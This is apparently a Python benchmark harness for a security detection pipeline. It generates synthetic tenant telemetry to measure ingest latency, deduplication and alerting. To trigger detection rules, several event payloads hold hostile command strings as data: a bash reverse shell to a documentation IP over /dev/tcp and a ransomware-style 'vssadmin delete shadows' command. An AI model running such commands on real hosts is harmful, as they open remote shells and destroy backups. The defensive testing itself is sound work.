from __future__ import annotations

import argparse
import concurrent.futures
import json
import math
import pathlib
import sys
import time
import urllib.error
import urllib.request
import uuid
from datetime import datetime, timedelta, timezone
from typing import Any
from urllib.parse import urlparse

API_ROOT = pathlib.Path(__file__).resolve().parents[1]
if str(API_ROOT) not in sys.path:
    sys.path.insert(0, str(API_ROOT))

from app.core.security import ActorPrincipal  # noqa: E402
from app.detection.engine import DetectionEngine, load_rules_from_directory  # noqa: E402
from app.repositories.storage import InMemorySovereignRepository  # noqa: E402
from app.services.pipeline import SovereignDefensePipeline  # noqa: E402

RULES_DIR = API_ROOT / "rules"
DEFAULT_ALLOWED_BENCHMARK_HOSTS = frozenset(
    {"127.0.0.1", "localhost", "govshield-api", "govshield-ingest"}
)


def resolve_safe_benchmark_target(
    target_url: str,
    allowed_hosts: frozenset[str] = DEFAULT_ALLOWED_BENCHMARK_HOSTS,
) -> str:
    parsed = urlparse((target_url or "").strip())
    if parsed.scheme not in ("http", "https"):
        raise ValueError("Benchmark HTTP target must use http or https scheme.")
    if parsed.username or parsed.password:
        raise ValueError("Benchmark HTTP target must not contain embedded credentials.")
    host = (parsed.hostname or "").lower()
    if host not in allowed_hosts:
        raise ValueError(
            f"Benchmark host '{host}' blocked. Allowed on-prem targets: {sorted(allowed_hosts)}"
        )
    return target_url.strip()


def percentile_ms(sorted_latencies_ms: list[float], pct: float) -> float:
    if not sorted_latencies_ms:
        return 0.0
    rank = max(0, min(len(sorted_latencies_ms) - 1, math.ceil((pct / 100.0) * len(sorted_latencies_ms)) - 1))
    return round(sorted_latencies_ms[rank], 4)


def build_synthetic_events(
    total_events: int,
    tenant_count: int = 3,
    duplicate_ratio: float = 0.05,
) -> tuple[list[str], list[dict[str, Any]]]:
    """
    Generates deterministic multi-tenant telemetry bursts covering:
      - Benign heartbeats & process executions
      - Webroot defacement FIM hits (gs-fim-webroot-defacement)
      - Ransomware backup tamper hits (gs-ransomware-backup-tamper)
      - Reverse shell process hits (gs-proc-reverse-shell)
      - Sliding-window auth bruteforce bursts (gs-auth-bruteforce-corr)
      - Intentional duplicate event_ids to verify idempotent deduplication
    """
    if total_events < 1:
        raise ValueError("total_events must be >= 1.")
    if tenant_count < 1:
        raise ValueError("tenant_count must be >= 1.")

    tenants = [str(uuid.uuid5(uuid.NAMESPACE_DNS, f"tenant-{i}.govshield.local")) for i in range(tenant_count)]
    base_time = datetime(2026, 12, 12, 12, 0, 0, tzinfo=timezone.utc)
    events: list[dict[str, Any]] = []

    duplicate_stride = int(round(1.0 / duplicate_ratio)) if duplicate_ratio > 0 else 0

    for i in range(total_events):
        tenant_id = tenants[i % tenant_count]
        occurred_at = (base_time + timedelta(milliseconds=i * 10)).isoformat().replace("+00:00", "Z")

        if duplicate_stride > 0 and i > 0 and i % duplicate_stride == 0:
            # Replay an earlier event in the same tenant to verify idempotent deduplication
            events.append(dict(events[i - tenant_count if i >= tenant_count else 0]))
            continue

        event_id = str(uuid.uuid5(uuid.NAMESPACE_OID, f"bench-ev-{i}"))
        mod = i % 20

        if mod == 0:
            event_type = "file_integrity"
            severity = "critical"
            payload = {"path": "/var/www/html/index.php", "action": "modified", "sha256": f"{i:064x}"}
        elif mod == 5:
            event_type = "process_exec"
            severity = "critical"
            payload = {"cmdline": "vssadmin delete shadows /all /quiet", "user": "www-data"}
        elif mod == 10:
            event_type = "process_exec"
            severity = "high"
            payload = {"cmdline": "bash -i >& /dev/tcp/198.51.100.42/4444 0>&1", "user": "www-data"}
        elif mod in (12, 13, 14, 15, 16):
            event_type = "auth_event"
            severity = "medium"
            payload = {
                "outcome": "failed",
                "service": "sshd",
                "source_ip": "203.0.113.55",
                "username": "root",
            }
        else:
            event_type = "agent_heartbeat"
            severity = "info"
            payload = {"agent_uptime_sec": 3600 + i, "ring_buffer_depth": i % 64}

        # Keep hostnames stable for auth bruteforce correlation bursts within each tenant
        host_idx = (i // 20) % 4 if mod in (12, 13, 14, 15, 16) else (i % 16)
        events.append(
            {
                "schema_version": "0.1.0",
                "event_id": event_id,
                "tenant_id": tenant_id,
                "agent_id": f"bd-node-{host_idx:02d}",
                "host": {"hostname": f"srv-bd-{host_idx:02d}", "os": "linux", "arch": "amd64"},
                "event_type": event_type,
                "severity_hint": severity,
                "occurred_at": occurred_at,
                "payload": payload,
            }
        )

    return tenants, events


def run_inprocess_benchmark(
    total_events: int = 2000,
    tenant_count: int = 3,
    duplicate_ratio: float = 0.05,
) -> dict[str, Any]:
    """
    Benchmarks the real Phase 3/5 SovereignDefensePipeline end-to-end:
    Event Schema v0 validation -> Idempotent storage -> 4-rule Sigma detection &
    stateful sliding-window correlation -> Tamper-evident WORM SHA-256 audit chain.
    """
    tenants, events = build_synthetic_events(
        total_events=total_events,
        tenant_count=tenant_count,
        duplicate_ratio=duplicate_ratio,
    )
    repo = InMemorySovereignRepository()
    engine = DetectionEngine(load_rules_from_directory(RULES_DIR))
    pipeline = SovereignDefensePipeline(repository=repo, engine=engine)

    ingestors = {
        tid: ActorPrincipal(sub=f"bench-ingestor-{idx}", role="agent_ingestor", tenant_id=tid)
        for idx, tid in enumerate(tenants)
    }

    latencies_ms: list[float] = []
    accepted_unique = 0
    duplicates_suppressed = 0
    alerts_generated = 0
    validation_errors = 0

    wall_start = time.perf_counter()
    for idx, event in enumerate(events):
        tid = event["tenant_id"]
        t0 = time.perf_counter()
        try:
            outcome = pipeline.ingest_event(
                actor=ingestors[tid],
                raw_event=event,
                request_id=f"bench-req-{idx}",
            )
            if outcome.get("duplicate"):
                duplicates_suppressed += 1
            else:
                accepted_unique += 1
                alerts_generated += len(outcome.get("alerts_generated") or [])
        except Exception:
            validation_errors += 1
        latencies_ms.append((time.perf_counter() - t0) * 1000.0)
    wall_elapsed_sec = max(time.perf_counter() - wall_start, 1e-6)

    # Verify cryptographic SHA-256 WORM chain across every benchmark tenant
    worm_chains: dict[str, dict[str, Any]] = {}
    all_chains_valid = True
    for idx, tid in enumerate(tenants):
        auditor = ActorPrincipal(
            sub=f"bench-auditor-{idx}",
            role="auditor_readonly",
            tenant_id=tid,
            mfa_verified=True,
        )
        chain_result = pipeline.verify_tenant_audit_chain(auditor, tid)
        worm_chains[tid] = chain_result
        if not chain_result["valid"]:
            all_chains_valid = False

    latencies_ms.sort()
    measured_eps = round(total_events / wall_elapsed_sec, 2)

    return {
        "mode": "inprocess_pipeline",
        "total_events": total_events,
        "tenant_count": tenant_count,
        "accepted_unique": accepted_unique,
        "duplicates_suppressed": duplicates_suppressed,
        "alerts_generated": alerts_generated,
        "validation_errors": validation_errors,
        "elapsed_seconds": round(wall_elapsed_sec, 4),
        "measured_eps": measured_eps,
        "latency_ms": {
            "p50": percentile_ms(latencies_ms, 50),
            "p95": percentile_ms(latencies_ms, 95),
            "p99": percentile_ms(latencies_ms, 99),
            "max": round(latencies_ms[-1], 4) if latencies_ms else 0.0,
        },
        "worm_chain_all_valid": all_chains_valid,
        "worm_entries_verified": sum(c["checked_entries"] for c in worm_chains.values()),
    }


def run_http_benchmark(
    target_url: str,
    total_events: int = 1000,
    tenant_count: int = 2,
    workers: int = 8,
    bearer_token: str | None = None,
) -> dict[str, Any]:
    """Drives concurrent HTTP POST bursts against an allowlisted local/on-prem ingest or API host."""
    safe_url = resolve_safe_benchmark_target(target_url)
    _, events = build_synthetic_events(
        total_events=total_events,
        tenant_count=tenant_count,
        duplicate_ratio=0.02,
    )

    headers = {"Content-Type": "application/json", "Accept": "application/json"}
    if bearer_token:
        headers["Authorization"] = f"Bearer {bearer_token}"

    def _send_one(event: dict[str, Any]) -> tuple[bool, float]:
        body = json.dumps(event).encode("utf-8")
        req = urllib.request.Request(safe_url, data=body, headers=headers, method="POST")
        t0 = time.perf_counter()
        try:
            with urllib.request.urlopen(req, timeout=5.0) as resp:
                ok = 200 <= resp.status < 300
        except (urllib.error.URLError, TimeoutError, OSError):
            ok = False
        return ok, (time.perf_counter() - t0) * 1000.0

    wall_start = time.perf_counter()
    latencies_ms: list[float] = []
    succeeded = 0
    failed = 0

    with concurrent.futures.ThreadPoolExecutor(max_workers=max(1, min(workers, 64))) as pool:
        for ok, lat_ms in pool.map(_send_one, events):
            latencies_ms.append(lat_ms)
            if ok:
                succeeded += 1
            else:
                failed += 1

    wall_elapsed_sec = max(time.perf_counter() - wall_start, 1e-6)
    latencies_ms.sort()

    return {
        "mode": "http_target",
        "target_url": safe_url,
        "workers": workers,
        "total_events": total_events,
        "succeeded": succeeded,
        "failed": failed,
        "elapsed_seconds": round(wall_elapsed_sec, 4),
        "measured_eps": round(total_events / wall_elapsed_sec, 2),
        "latency_ms": {
            "p50": percentile_ms(latencies_ms, 50),
            "p95": percentile_ms(latencies_ms, 95),
            "p99": percentile_ms(latencies_ms, 99),
            "max": round(latencies_ms[-1], 4) if latencies_ms else 0.0,
        },
    }


def main() -> None:
    parser = argparse.ArgumentParser(
        description="GovShield Phase 6 Ingest & Detection Load Benchmark Harness"
    )
    parser.add_argument("--events", type=int, default=2000, help="Total events per round.")
    parser.add_argument("--tenants", type=int, default=3, help="Number of isolated tenants.")
    parser.add_argument("--workers", type=int, default=8, help="HTTP worker concurrency.")
    parser.add_argument(
        "--duration-seconds",
        type=int,
        default=0,
        help="Optional continuous soak duration in seconds (0 runs a single round).",
    )
    parser.add_argument(
        "--http-target",
        type=str,
        default="",
        help="Optional allowlisted local/on-prem HTTP endpoint (e.g., http://127.0.0.1:8081/v0/ingest).",
    )
    parser.add_argument("--bearer-token", type=str, default="", help="Optional OIDC Bearer JWT.")
    args = parser.parse_args()

    deadline = time.monotonic() + max(0, args.duration_seconds)
    rounds = 0
    last_report: dict[str, Any] = {}
    while True:
        rounds += 1
        if args.http_target:
            last_report = run_http_benchmark(
                target_url=args.http_target,
                total_events=args.events,
                tenant_count=args.tenants,
                workers=args.workers,
                bearer_token=args.bearer_token or None,
            )
        else:
            last_report = run_inprocess_benchmark(
                total_events=args.events,
                tenant_count=args.tenants,
            )
        if args.duration_seconds <= 0 or time.monotonic() >= deadline:
            break
    last_report["rounds_completed"] = rounds
    print(json.dumps(last_report, indent=2))


if __name__ == "__main__":
    main()
